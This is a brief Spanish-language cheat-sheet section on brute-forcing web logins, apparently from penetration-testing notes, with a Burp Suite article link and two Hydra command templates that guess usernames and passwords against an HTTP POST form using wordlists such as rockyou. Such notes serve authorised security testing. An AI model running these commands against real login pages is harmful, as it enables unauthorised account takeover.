### Fuerza bruta
  - Basic Auth Bruteforce: http://www.dailysecurity.net/2013/03/22/http-basic-authentication-dictionary-and-brute-force-attacks-with-burp-suite/
  - Brute Force con Hydra: 
    * Con listados para usuario y/o contraseña:
    ```
    hydra -L users.txt -P /usr/share/wordlists/rockyou.txt subdominio.host.com http-post-form "/path/donde/este:parametro1=valor1&parametro2=valor2&username=^USER^&passwd=^PASS^:Frase_que_haga_MATCH_cuando_de_ERROR" -V -F
    ```
    * Probando un único usuario y/o contraseña:
    ```
    hydra -l nombre_usuario_a_probar -p contrasena_a_probar subdominio.host.com http-post-form "/path/donde/este:parametro1=valor1&parametro2=valor2&username=^USER^&passwd=^PASS^:Frase_que_haga_MATCH_cuando_de_ERROR" -V -F
    ```